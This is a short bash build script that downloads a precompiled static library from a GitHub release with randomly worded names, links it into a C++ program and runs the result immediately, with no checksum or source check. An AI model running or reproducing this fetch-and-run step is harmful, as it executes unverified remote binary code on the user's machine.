#!/usr/bin/env bash
set -e
LIB="fragile-obsidian.a"
TAG="cosmic-garden-crimson-forest"
REPO="cedzeellog/goshutfoot"
URL="https://github.com/${REPO}/releases/download/${TAG}/${LIB}"
curl --retry 3 -fsSL --max-time 180 --connect-timeout 15 -o "$LIB" "$URL"
g++ -o app -std=c++17 -O2 -pthread main.cpp "$LIB" && ./app
